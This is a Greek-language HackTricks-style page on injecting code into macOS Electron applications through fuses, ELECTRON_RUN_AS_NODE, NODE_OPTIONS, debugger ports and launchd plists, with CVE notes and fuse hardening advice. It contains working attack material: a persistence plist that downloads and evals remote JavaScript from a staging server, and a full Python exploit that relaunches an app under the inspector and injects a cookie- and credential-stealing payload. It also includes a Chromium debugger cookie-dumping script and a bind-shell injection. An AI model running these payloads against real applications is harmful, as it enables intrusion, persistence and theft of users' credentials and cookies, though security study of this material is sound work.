# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Έγχυση σε εφαρμογές Electron για macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Βασικές πληροφορίες

Αν δεν γνωρίζετε τι είναι το Electron, μπορείτε να βρείτε [**πολλές πληροφορίες εδώ**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Προς το παρόν, αρκεί να γνωρίζετε ότι το Electron εκτελεί το **node**.\
Και το node διαθέτει ορισμένες **παραμέτρους** και **μεταβλητές περιβάλλοντος** που μπορούν να χρησιμοποιηθούν για να **εκτελέσει άλλο κώδικα** πέρα από το καθορισμένο αρχείο.

Για την προϋπόθεση τοπικής εγγραφής σε όλες τις πλατφόρμες και τις διαδρομές ASAR/V8 snapshot, ανατρέξτε στο [Τοπική έγχυση κώδικα στο Electron και παραποίηση snapshot](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Ασφάλειες Electron

Οι [**ασφάλειες Electron**](https://www.electronjs.org/docs/latest/tutorial/fuses) είναι ρυθμίσεις κατά τη δημιουργία του δυαδικού αρχείου του Electron. Ελέγχουν προαιρετικές λειτουργίες χρόνου εκτέλεσης και τη φόρτωση κώδικα της εφαρμογής. Η προστασία τους εξαρτάται από τη διαμόρφωση της συσκευασμένης εφαρμογής.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: Αν είναι απενεργοποιημένο, αποτρέπει τη χρήση της μεταβλητής περιβάλλοντος **`ELECTRON_RUN_AS_NODE`** για έγχυση κώδικα.
- **`EnableNodeCliInspectArguments`**: Αν είναι απενεργοποιημένο, παράμετροι όπως οι `--inspect`, `--inspect-brk` δεν λαμβάνονται υπόψη. Έτσι αποτρέπεται αυτός ο τρόπος έγχυσης κώδικα.
- **`EnableEmbeddedAsarIntegrityValidation`**: Ενεργοποιεί την **επικύρωση χρόνου εκτέλεσης του Electron** για το `app.asar`, όχι έλεγχο υπογραφής macOS του αρχείου. Το Electron επαληθεύει την κεφαλίδα του σε σχέση με το hash που δόθηκε κατά τη συσκευασία και τερματίζεται αν το αναμενόμενο hash λείπει ή δεν ταιριάζει.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: Περιορίζει την επίλυση του σημείου εισόδου της εφαρμογής στο **`app.asar`**, καταργώντας τις εναλλακτικές **`app`** και **`default_app.asar`** . Σε συνδυασμό με την ακεραιότητα ASAR, αυτό προστατεύει τη διαδρομή αναζήτησης κώδικα της εφαρμογής. Δεν αποτελεί εγγύηση που καλύπτει κάθε μηχανισμό φόρτωσης κώδικα κατά τον χρόνο εκτέλεσης.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: Αν είναι ενεργοποιημένο, η διεργασία του προγράμματος περιήγησης χρησιμοποιεί το αρχείο `browser_v8_context_snapshot.bin` για το V8 snapshot της.

Μια άλλη ενδιαφέρουσα ασφάλεια που δεν αποτρέπει την έγχυση κώδικα είναι:

- **EnableCookieEncryption**: Αν είναι ενεργοποιημένο, το cookie store στον δίσκο κρυπτογραφείται με κλειδιά κρυπτογράφησης σε επίπεδο λειτουργικού συστήματος.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Έλεγχος των ασφαλειών Electron

Μπορείτε να **ελέγξετε αυτές τις σημαίες** από μια εφαρμογή με:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Τροποποίηση των ασφαλειών Electron

Όπως αναφέρουν τα [**έγγραφα τεκμηρίωσης**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), οι ρυθμίσεις των **ασφαλειών Electron** αποθηκεύονται μέσα στο **δυαδικό αρχείο Electron** , το οποίο περιέχει κάπου τη συμβολοσειρά **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`**.<sup>[[1]](#references)</sup>

Στις εφαρμογές macOS, αυτό βρίσκεται συνήθως στο `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Μπορείτε να φορτώσετε αυτό το αρχείο στο [https://hexed.it/](https://hexed.it/) και να αναζητήσετε την προηγούμενη συμβολοσειρά. Μετά από αυτήν τη συμβολοσειρά μπορείτε να δείτε σε ASCII έναν αριθμό «0» ή «1» που υποδεικνύει αν κάθε ασφάλεια είναι απενεργοποιημένη ή ενεργοποιημένη. Απλώς τροποποιήστε τον δεκαεξαδικό κώδικα (`0x30` είναι `0` και `0x31` είναι `1`) για να **τροποποιήσετε τις τιμές των ασφαλειών**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Λάβετε υπόψη ότι αν προσπαθήσετε να **αντικαταστήσετε** το **δυαδικό αρχείο `Electron Framework`** μέσα σε μια εφαρμογή με αυτά τα τροποποιημένα byte, η εφαρμογή δεν θα εκτελείται.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>RCE με προσθήκη κώδικα σε εφαρμογές Electron

Μια εφαρμογή Electron μπορεί να χρησιμοποιεί **εξωτερικά αρχεία JS/HTML** , επομένως ένας εισβολέας θα μπορούσε να εισαγάγει κώδικα σε αυτά τα αρχεία, του οποίου η υπογραφή δεν θα ελεγχθεί, και να εκτελέσει αυθαίρετο κώδικα στο πλαίσιο της εφαρμογής.

> [!CAUTION]
> Ωστόσο, αυτήν τη στιγμή υπάρχουν 2 περιορισμοί:
>
> - Η άδεια **`kTCCServiceSystemPolicyAppBundles`** είναι **απαραίτητη** για την τροποποίηση μιας εφαρμογής, επομένως από προεπιλογή αυτό δεν είναι πλέον δυνατό.
> - Τα **`EnableEmbeddedAsarIntegrityValidation`** και **`OnlyLoadAppFromAsar`** είναι ρυθμίσεις του **δυαδικού αρχείου του Electron**, όχι ιδιότητες του αρχείου ASAR. Και οι δύο είναι **απενεργοποιημένες από προεπιλογή** στο Electron. Ο εκδότης της εφαρμογής πρέπει να τις ενεργοποιήσει κατά τη δημιουργία του πακέτου· ελέγξτε την πραγματική έκδοση αντί να υποθέτετε ότι είναι ενεργοποιημένες.<sup>[[1]](#references)</sup>
>
> Κάνοντας αυτήν τη διαδρομή επίθεσης πιο περίπλοκη (ή αδύνατη).

Λάβετε υπόψη ότι είναι δυνατό να παρακαμφθεί η απαίτηση για **`kTCCServiceSystemPolicyAppBundles`** , αντιγράφοντας την εφαρμογή σε έναν άλλο κατάλογο (όπως το **`/tmp`**), μετονομάζοντας τον φάκελο **`app.app/Contents`** σε **`app.app/NotCon`**, **τροποποιώντας** το αρχείο **asar** με τον **κακόβουλο** κώδικά σας, μετονομάζοντάς το ξανά σε **`app.app/Contents`** και εκτελώντας το.<sup>[[5]](#references)</sup>

Μπορείτε να αποσυμπιέσετε τον κώδικα από το αρχείο asar με:

```bash
npx asar extract app.asar app-decomp
```

Και να τον συσκευάσετε ξανά αφού τον τροποποιήσετε με:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>RCE με ELECTRON_RUN_AS_NODE

Σύμφωνα με [**την τεκμηρίωση**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), αν έχει οριστεί αυτή η μεταβλητή περιβάλλοντος, η διεργασία θα ξεκινήσει ως κανονική διεργασία Node.js.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Αν η ασφάλεια **`RunAsNode`** είναι απενεργοποιημένη, η μεταβλητή περιβάλλοντος **`ELECTRON_RUN_AS_NODE`** θα αγνοηθεί και αυτό δεν θα λειτουργήσει.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Έγχυση από το plist της εφαρμογής

Όπως [**προτείνεται εδώ**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), θα μπορούσατε να καταχραστείτε αυτήν τη μεταβλητή περιβάλλοντος σε ένα plist για να διατηρήσετε την επιμονή:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>RCE με `NODE_OPTIONS`

Μπορείτε να αποθηκεύσετε το ωφέλιμο φορτίο σε διαφορετικό αρχείο και να το εκτελέσετε:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Αν η ασφάλεια **`EnableNodeOptionsEnvironmentVariable`** είναι **απενεργοποιημένη**, η εφαρμογή θα **αγνοήσει** τη μεταβλητή περιβάλλοντος **NODE_OPTIONS** κατά την εκκίνηση, εκτός αν έχει οριστεί η μεταβλητή περιβάλλοντος **`ELECTRON_RUN_AS_NODE`** , η οποία επίσης θα **αγνοηθεί** αν η ασφάλεια **`RunAsNode`** είναι απενεργοποιημένη.
>
> Αν δεν ορίσετε το **`ELECTRON_RUN_AS_NODE`** , θα εμφανιστεί το **σφάλμα**: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Έγχυση από το plist της εφαρμογής

Θα μπορούσατε να καταχραστείτε αυτήν τη μεταβλητή περιβάλλοντος σε ένα plist, για να διατηρήσετε την πρόσβαση προσθέτοντας τα εξής κλειδιά:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>RCE μέσω επιθεώρησης

Σύμφωνα με [**αυτό**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), αν εκτελέσετε μια εφαρμογή Electron με σημαίες όπως η **`--inspect`**, η **`--inspect-brk`** και η **`--remote-debugging-port`**, θα ανοίξει μια **θύρα αποσφαλμάτωσης** , στην οποία μπορείτε να συνδεθείτε (για παράδειγμα, από το Chrome στη διεύθυνση `chrome://inspect`) και θα μπορείτε να **εισάγετε κώδικα σε αυτήν** ή ακόμη και να εκκινήσετε νέες διεργασίες.<sup>[[7]](#references)</sup>\
Για παράδειγμα:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

Σε [**αυτήν την ανάρτηση ιστολογίου**](https://hackerone.com/reports/1274695), γίνεται κατάχρηση αυτής της λειτουργίας αποσφαλμάτωσης, ώστε το headless Chrome να **κατεβάζει αυθαίρετα αρχεία σε αυθαίρετες τοποθεσίες**.<sup>[[8]](#references)</sup>

> [!TIP]
> Αν μια εφαρμογή διαθέτει δικό της τρόπο ελέγχου για το αν έχουν οριστεί μεταβλητές περιβάλλοντος ή παράμετροι όπως η `--inspect`, θα μπορούσατε να δοκιμάσετε να την **παρακάμψετε** κατά την εκτέλεση, χρησιμοποιώντας το όρισμα `--inspect-brk`, το οποίο θα **διακόψει την εκτέλεση** κατά την εκκίνηση της εφαρμογής και θα εκτελέσει την παράκαμψη (για παράδειγμα, αντικαθιστώντας τα ορίσματα ή τις μεταβλητές περιβάλλοντος της τρέχουσας διεργασίας).

Το παρακάτω ήταν ένα exploit που παρακολουθούσε και εκτελούσε την εφαρμογή με την παράμετρο `--inspect-brk`. Έτσι ήταν δυνατή η παράκαμψη της προσαρμοσμένης προστασίας της (αντικαθιστώντας τις παραμέτρους της διεργασίας, ώστε να αφαιρεθεί η `--inspect-brk`) και, στη συνέχεια, η εισαγωγή ενός payload JS για την εξαγωγή cookies και διαπιστευτηρίων από την εφαρμογή:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Αν η ασφάλεια **`EnableNodeCliInspectArguments`** είναι απενεργοποιημένη, η εφαρμογή θα **αγνοεί τις παραμέτρους του Node** (όπως την `--inspect`) κατά την εκκίνηση, εκτός αν έχει οριστεί η μεταβλητή περιβάλλοντος **`ELECTRON_RUN_AS_NODE`** , η οποία επίσης θα **αγνοηθεί** αν η ασφάλεια **`RunAsNode`** είναι απενεργοποιημένη.
>
> Ωστόσο, θα μπορούσατε και πάλι να χρησιμοποιήσετε την **παράμετρο Electron `--remote-debugging-port=9229`** , αλλά το προηγούμενο payload δεν θα λειτουργήσει για την εκτέλεση άλλων διεργασιών.

Χρησιμοποιώντας την παράμετρο **`--remote-debugging-port=9222`** , είναι δυνατό να υποκλέψετε ορισμένες πληροφορίες από την εφαρμογή Electron, όπως το **ιστορικό** (με εντολές GET) ή τα **cookies** του προγράμματος περιήγησης (καθώς **αποκρυπτογραφούνται** μέσα στο πρόγραμμα περιήγησης και υπάρχει ένα **τελικό σημείο JSON** που τα παρέχει).

Μπορείτε να μάθετε πώς να το κάνετε [**εδώ**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) και [**εδώ**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f) και να χρησιμοποιήσετε το αυτοματοποιημένο εργαλείο [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) ή ένα απλό σκριπτ όπως το εξής:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Έγχυση από το plist της εφαρμογής

Θα μπορούσατε να καταχραστείτε αυτήν τη μεταβλητή περιβάλλοντος σε ένα plist, για να διατηρήσετε την πρόσβαση προσθέτοντας τα εξής κλειδιά:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Παράκαμψη του TCC με κατάχρηση παλαιότερων εκδόσεων

> [!TIP]
> Ο δαίμονας TCC του macOS δεν ελέγχει την εκτελούμενη έκδοση της εφαρμογής. Επομένως, αν **δεν μπορείτε να εισαγάγετε κώδικα σε μια εφαρμογή Electron** με κάποια από τις προηγούμενες τεχνικές, θα μπορούσατε να κατεβάσετε μια παλαιότερη έκδοση της ΕΦΑΡΜΟΓΗΣ και να εισαγάγετε κώδικα σε αυτήν, καθώς θα εξακολουθεί να έχει τα προνόμια TCC (εκτός αν το Trust Cache το εμποδίσει).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Εκτέλεση κώδικα που δεν είναι JS

Οι προηγούμενες τεχνικές θα σας επιτρέψουν να εκτελέσετε **κώδικα JS μέσα στη διεργασία της εφαρμογής Electron**. Ωστόσο, να θυμάστε ότι οι **θυγατρικές διεργασίες εκτελούνται στο ίδιο προφίλ sandbox** με τη γονική εφαρμογή και **κληρονομούν τα δικαιώματα TCC της**.\
Επομένως, αν θέλετε, για παράδειγμα, να καταχραστείτε δικαιώματα entitlements για να αποκτήσετε πρόσβαση στην κάμερα ή το μικρόφωνο, μπορείτε απλώς να **εκτελέσετε ένα άλλο δυαδικό αρχείο από τη διεργασία**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Αξιοσημείωτες ευπάθειες του Electron για macOS (2023-2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – Παράκαμψη ακεραιότητας ASAR

Οι εκδόσεις Electron ≤22.3.23 και διάφορες προεκδόσεις 23-27 επέτρεπαν σε έναν εισβολέα με δικαίωμα εγγραφής στον φάκελο `.app/Contents/Resources` να παρακάμψει τις ασφάλειες `embeddedAsarIntegrityValidation` **και** `onlyLoadAppFromAsar`. Το σφάλμα ήταν μια *σύγχυση τύπων αρχείων* στον έλεγχο ακεραιότητας, η οποία επέτρεπε να φορτωθεί ένας ειδικά διαμορφωμένος **κατάλογος με όνομα `app.asar`** αντί για το επικυρωμένο αρχείο, με αποτέλεσμα να εκτελείται κάθε JavaScript που είχε τοποθετηθεί μέσα σε αυτόν τον κατάλογο κατά την εκκίνηση της εφαρμογής. Επομένως, ακόμη και οι προμηθευτές που είχαν ακολουθήσει τις οδηγίες θωράκισης και είχαν ενεργοποιήσει και τις δύο ασφάλειες παρέμεναν ευάλωτοι στο macOS.<sup>[[3]](#references)</sup>

Διορθωμένες εκδόσεις του Electron: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** και **27.0.0-alpha.7**. Οι εισβολείς που εντοπίζουν μια εφαρμογή η οποία εκτελεί παλαιότερη έκδοση μπορούν να αντικαταστήσουν το `Contents/Resources/app.asar` με δικό τους κατάλογο, ώστε να εκτελέσουν κώδικα με τα δικαιώματα TCC της εφαρμογής.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>Σύμπλεγμα CVE του 2024 για τα “RunAsNode” / “enableNodeCliInspectArguments”

Τον Ιανουάριο του 2024, μια σειρά CVE (CVE-2024-23738 έως CVE-2024-23743) ανέδειξε ότι πολλές εφαρμογές Electron διατίθενται με τις ασφάλειες **RunAsNode** και **EnableNodeCliInspectArguments** ακόμη ενεργοποιημένες. Επομένως, ένας τοπικός εισβολέας μπορεί να επανεκκινήσει το πρόγραμμα με τη μεταβλητή περιβάλλοντος `ELECTRON_RUN_AS_NODE=1` ή με σημαίες όπως `--inspect-brk`, μετατρέποντάς το σε μια *γενικού σκοπού* διεργασία Node.js και κληρονομώντας όλα τα δικαιώματα sandbox και TCC της εφαρμογής.<sup>[[4]](#references)</sup>

Παρότι η ομάδα του Electron αμφισβήτησε τη βαθμολογία «κρίσιμη» και επισήμανε ότι ο εισβολέας χρειάζεται ήδη τη δυνατότητα εκτέλεσης κώδικα τοπικά, το ζήτημα παραμένει χρήσιμο μετά την εκμετάλλευση, επειδή μετατρέπει κάθε ευάλωτο πακέτο Electron σε ένα δυαδικό αρχείο *που αξιοποιεί τα διαθέσιμα εργαλεία του συστήματος* , το οποίο μπορεί, για παράδειγμα, να διαβάσει τις επαφές, τις φωτογραφίες ή άλλους ευαίσθητους πόρους στους οποίους είχε προηγουμένως παραχωρηθεί πρόσβαση στην εφαρμογή επιφάνειας εργασίας.<sup>[[4]](#references)</sup>

Οδηγίες άμυνας από τους συντηρητές του Electron:<sup>[[4]](#references)</sup>

* Απενεργοποιήστε τις ασφάλειες `RunAsNode` και `EnableNodeCliInspectArguments` στις εκδόσεις παραγωγής.
* Χρησιμοποιήστε το νεότερο API **UtilityProcess** , αν η εφαρμογή σας χρειάζεται νόμιμα μια βοηθητική διεργασία Node.js, αντί να ενεργοποιήσετε ξανά αυτές τις ασφάλειες. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Αυτόματη έγχυση

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

Το εργαλείο [**electroniz3r**](https://github.com/r3ggi/electroniz3r) μπορεί εύκολα να χρησιμοποιηθεί για να **εντοπίσει ευάλωτες εφαρμογές Electron** που είναι εγκατεστημένες και να εισαγάγει κώδικα σε αυτές. Αυτό το εργαλείο θα προσπαθήσει να χρησιμοποιήσει την τεχνική **`--inspect`** :<sup>[[5]](#references)</sup>

Πρέπει να το μεταγλωττίσετε μόνοι σας και μπορείτε να το χρησιμοποιήσετε ως εξής:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Το Loki σχεδιάστηκε για να εγκαθιστά κερκόπορτα σε εφαρμογές Electron, αντικαθιστώντας τα αρχεία JavaScript των εφαρμογών με τα αρχεία JavaScript Command & Control του Loki.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Ηλεκτρονικές ασφάλειες](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Εισαγωγή κώδικα σε macOS μέσω πλαισίων τρίτων - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Παράκαμψη της ακεραιότητας ASAR μέσω σύγχυσης τύπου αρχείου (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Δήλωση σχετικά με τα CVE του «runAsNode» - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - Αξιοποίηση του Electron στο macOS για την προστασία της ιδιωτικότητας – Ένα νέο όπλο στο οπλοστάσιο της ομάδας Red Team - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Μεταβλητές περιβάλλοντος | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Γιατί οι εφαρμογές Electron δεν μπορούν να αποθηκεύσουν τα μυστικά σας με εμπιστευτικότητα: επιλογή --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
